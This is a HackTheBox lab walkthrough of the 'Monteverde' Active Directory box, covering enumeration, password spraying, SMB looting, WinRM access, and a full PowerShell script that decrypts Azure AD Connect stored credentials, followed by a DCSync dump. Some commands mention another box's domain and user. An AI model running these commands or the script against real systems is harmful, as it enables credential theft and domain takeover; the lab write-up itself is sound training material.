# Welcome Everyone!

Today, the Monteverde machine (medium-rated) from HackTheBox was completed and documented. This box focuses on exploiting an Active Directory environment that also covered leveraging Azure AD Connect replications permissions's features.
Without further ado, let’s get started!

![image](/HTB/Monteverde/Monteverde_images/1.png)

## **Information Gathering / Reconnaissance**

First, an aggressive Nmap scan was performed with service detection and NSE’s default scripts execution to gather as much information about the target, through the following command: `nmap -sS -sV sC <TARGET_IP> --max-rate 5000 -oN nmap_results.txt`

![image](/HTB/Monteverde/Monteverde_images/2.png)

Multiple services have been identified as publicly accessible through the following open ports:

53 - **DNS**

88 - **Kerberos**

135 - **RPC** (msrpc)

139 - **NetBIOS**

386 - **LDAP**

445 - **SMB**

636 - **LDAPS**

5985 - **WinRM**

Moreover, NSE’s scripts allowed to identify the following **Active Directory domain name**: `MEGABANK.LOCAL`.

The recolted information confirmed that an **AD** environment was targeted.

## Enumeration

Since no credentials were provided earlier, **anonymous binds** were attempted over multiple discovered protocols, and it **worked**. Although the default Guest account has been disabled, an anonymous LDAP bind was performed to extract valid usernames from domain objects. The following command was achieved with **NetExec** to perform this, over the LDAP protocol: 

`nxc ldap <TARGET_IP> -u '' -p '' --users`

![image](/HTB/Monteverde/Monteverde_images/3.png)

Therefore, a user list was built.

![image](/HTB/Monteverde/Monteverde_images/4.png)

AS-REP Roasting was attempted to see whether any ASREP hash derived from users’s password could be extracted. However, no accounts were configured with the `DONT_REQUIRE_PREAUTH` flag set on.

![image](/HTB/Monteverde/Monteverde_images/5.png)

After multiple tests, I could identify that the `SABatchJobs` domain account uses its username as its password, which represents a critical misconfiguration. The following command served to identify the discovered weakness:

`nxc smb <TARGET_IP> -u users.txt -p users.txt --no-bruteforcing --continue-on-success`

![image](/HTB/Monteverde/Monteverde_images/6.png)

The command output confirmed the account takeover. Since an authenticated access was granted within the targeted AD domain, a collector-tool such as `bloodhound-python` could be used to gather LDAP objects data and concatenate it in a ZIP file that could be imported in **BloodHound,** in order to observe domain objects relations and discover sensitive permissions.

The following command was executed to achieve this:

`bloodhound-python -u r.thompson -p <PASSWORD> -d MEGABANK_LOCAL -ns <TARGET_IP> -c All --zip`

![image](/HTB/Monteverde/Monteverde_images/7.png)

Once the file imported in BH and ingested, data was analyzed through a graph, by clicking the *Explore* GUI’s button. Inspecting the ACL of the compromised user wasn’t revalant: no particular privileges were granted to it.

However, since an authenticated access have been gained, **Kerberoasting** was also attempted.

Similar to the AS-REP Roasting technique, this attack consists in querying a TGS to the KDC for a service account in order to crack the TGS-REP hash recovered, after the request completion. SInce two (`arksvc` and`BackupSvc`)services account were previously identified, two hashes could have been extracted:

(`impacket-GetUserSPNs cascade.local/r.thompson:<PASSWORD> -usersfile users.txt -dc-ip <TARGET_IP>`)

![image](/HTB/Monteverde/Monteverde_images/8.png)

However, this attack was also unsuccessful.

So further enumeration was led to gather additional information that could permit a deeper domain compromise.

An SMB share access was attempted as the `SABAtchJobs` compromised domain account. Indeed, several tools confirmed the granted permissions:

![image](/HTB/Monteverde/Monteverde_images/9.png)

Three non-standard shares were identified: `azure_uploads`, `E$` and `users$`.

The first SMB share didn’t contain anything, and since no write accesses were granted, no NTLMv2 grabbing (through malicious upload) was possible.

The second E$ share was forbidden to access. However, the last `users$` share revealed several directories concerning some domain accounts. The following command was executed to access the SMB share from Kali:

`smbclient //<TARGET_IP>/users$ -U SABatchJobs`

![image](/HTB/Monteverde/Monteverde_images/10.png)

As shown below, an intriguing *Microsoft Azure* file in XML format (`.xml`) was stored in the `mhope` directory. This file dangerously stored the mhope’s account password in plaintext.

![image](/HTB/Monteverde/Monteverde_images/11.png)

The recovered password was attempted through the **NetExec** tool to confirm whether the password has been left unchanged or not.

![image](/HTB/Monteverde/Monteverde_images/12.png)

4n0therD4y@n0th3r$

Indeed, account takeover was successful.

Getting back in BloodHound, it could have been identified that the compromised object was included in the ***Remote Management Groups***:

![image](/HTB/Monteverde/Monteverde_images/13.png)

In a same way the *Remote Desktop Users* group allows concerned members to manage the machine’s Windows system remotely through the RDP protocol, members of the *Remote Management Users* are allowed to access the system through WinRM protocol . Since the previous Nmap scan revealed that WinRM was accessible on port 5985 (standard port), the `DC01` Domain Controller system host could be accessed through the `evil-winrm` tool.

(`evil-winrm -i <TARGET_IP> -u mhope -p <PASSWORD>`)

![image](/HTB/Monteverde/Monteverde_images/14.png)

An initial foothold was successfully obtained on the `MONTEVERDE` machine’s system (Windows).

The first flag was accessible in the `C:\Users\mhope\Documents` directory.

![image](/HTB/Monteverde/Monteverde_images/15.png)

## Privilege Escalation

No particular local privileges were granted to the `mhope` user account.

![image](/HTB/Monteverde/Monteverde_images/16.png)

However, an uncommon `.Azure` folder was indentified on the user’s directory, which suggested that an ***Azure AD Connect*** instance was configured through the AD domain itself. Moreover, this folder stored several resources that was accessible by the current user:

![image](/HTB/Monteverde/Monteverde_images/17.png)

But no particular sensitive data could have been retrieved from this directory. However, BloodHound revealed that the user was a member of the ***Azure Admin*** group.

This documentation from the ‘*xpn’ blogger* explains in detail the process that was achieved. To make simple, it allows syncing Active Directory information with the cloud based version at the time, which act in a same way as a DCSync attack would do: the sensitive password associated with the primary **`Administrator`** privileged account could be retrieved, which could result in a complete compromise of the domain.

Indeed, the Mike Hope employee had the permissions needed to perform data replication over **Azure AD** services. Because Azure AD Connect runs the process as the local `Administrator`, the password could have been dumped successfully. Thus, the following PowerShell script was executed from the `evil-winrm` session to leverage the DRS (replication) permissions granted:

```
$client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Data Source=localhost;Initial Catalog=ADSync;Integrated Security=SSPI"
$client.Open()
$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT keyset_id, instance_id, entropy FROM mms_server_configuration"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$key_id = $reader.GetInt32(0)
$instance_id = $reader.GetGuid(1)
$entropy = $reader.GetGuid(2)
$reader.Close()

$cmd = $client.CreateCommand()
$cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
$reader = $cmd.ExecuteReader()
$reader.Read() | Out-Null
$config = $reader.GetString(0)
$crypted = $reader.GetString(1)
$reader.Close()

add-type -path 'C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll'
$km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager
$km.LoadKeySet($entropy, $instance_id, $key_id)
$key = $null
$km.GetActiveCredentialKey([ref]$key)
$key2 = $null
$km.GetKey(1, [ref]$key2)
$decrypted = $null
$key2.DecryptBase64ToString($crypted, [ref]$decrypted)

$domain = select-xml -Content $config -XPath "//parameter[@name='forest-login-domain']" | select @{Name = 'Domain'; Expression = {$_.node.InnerXML}}
$username = select-xml -Content $config -XPath "//parameter[@name='forest-login-user']" | select @{Name = 'Username'; Expression = {$_.node.InnerXML}}
$password = select-xml -Content $decrypted -XPath "//attribute" | select @{Name = 'Password'; Expression = {$_.node.InnerText}}

Write-Host ("Domain: " + $domain.Domain)
Write-Host ("Username: " + $username.Username)
Write-Host ("Password: " + $password.Password)
```

(’`localhost`’was replaced instead of ‘`(localdb)\.\ADSync`’ present in the original *xpn*’s *POC.* **Otherwise, it would not work…***)*

The PowerShell script shown above could have been hosted on a Python Server (with the `http.server` Python’s module) and downloaded from the target machine with the `certutil` Living-Off-The-Land binary:

![image](/HTB/Monteverde/Monteverde_images/18.png)

Finally, the malicious script could leverage the interposed Azure AD Connect replication permissions to critically extract the `*Administrator*`’s password:

![image](/HTB/Monteverde/Monteverde_images/19.png)

Since the password was directly extracted, the following technique would not be required to complete the room, but at this stage, an attacker could achieve DCSync directly to obtain **persistence on the domain** by extracting all user account’s NTLM hash.

This highly-privileged attack consists of impersonating DC’s role in a way to replicate sensitive data through the “***DRSUAPI***” ****RPC interface**. Indeed, Active Directory domains need **data replication** between Domain Controllers in order to synchronize everything properly within the AD domain. It is a legitimate feature in and of itself, and it also requires significant privileges. But since the Domain Administrator user account has been compromised, it was possible.

Please note this method is achieved through `-just-dc` because we are querying data replication to the target Domain Controller. Without it, the tool access local Windows registry hives through the `WindowsRegistry` service in order to retrieve hashes stored in the Security Account Manager (SAM) by decrypting it with the local **system bootKey** extracted from the `SYSTEM` hive, without any DRSUAPI method deployed. 

(the `impacket-secretsdump` tool is used here to execute a **DCSync** attack with the basic `MEGABANK.LOCAL*/administrator:<PASSWORD>@TARGET_IP*` syntax paired with `-just-dc`)

![image](/HTB/Monteverde/Monteverde_images/20.png)

Default Administrator’s privileges could enable an attacker to hijack the Domain Controller system host as a superuser, which could result in a full system compromise.

For example, `evil-winrm` could be used to gain a shell as it was done previously.

![image](/HTB/Monteverde/Monteverde_images/21.png)

Root flag was claimed in the local *administrator’s* `Desktop` directory.

![image](/HTB/Monteverde/Monteverde_images/22.png)

Monteverde — CHALLENGE COMPLETED

![image](/HTB/Monteverde/Monteverde_images/23.png)
## Conclusion

This challenge was quite random. Initial access and latteral movement were fairly easy. The privilege escalation was very specific and quite deprecated nowaday, since Entra ID exists now.

It was interesting to study a somber topic that was discovered by a Senior! 

More seriously, before the PE, all was well thought out. I can’t stop learn, I love it, although my brain couldn’t follow for long since a POC had to be corrected manually at a SQL level (although no mention was made nowhere in the box).

## Thank you for reading!!
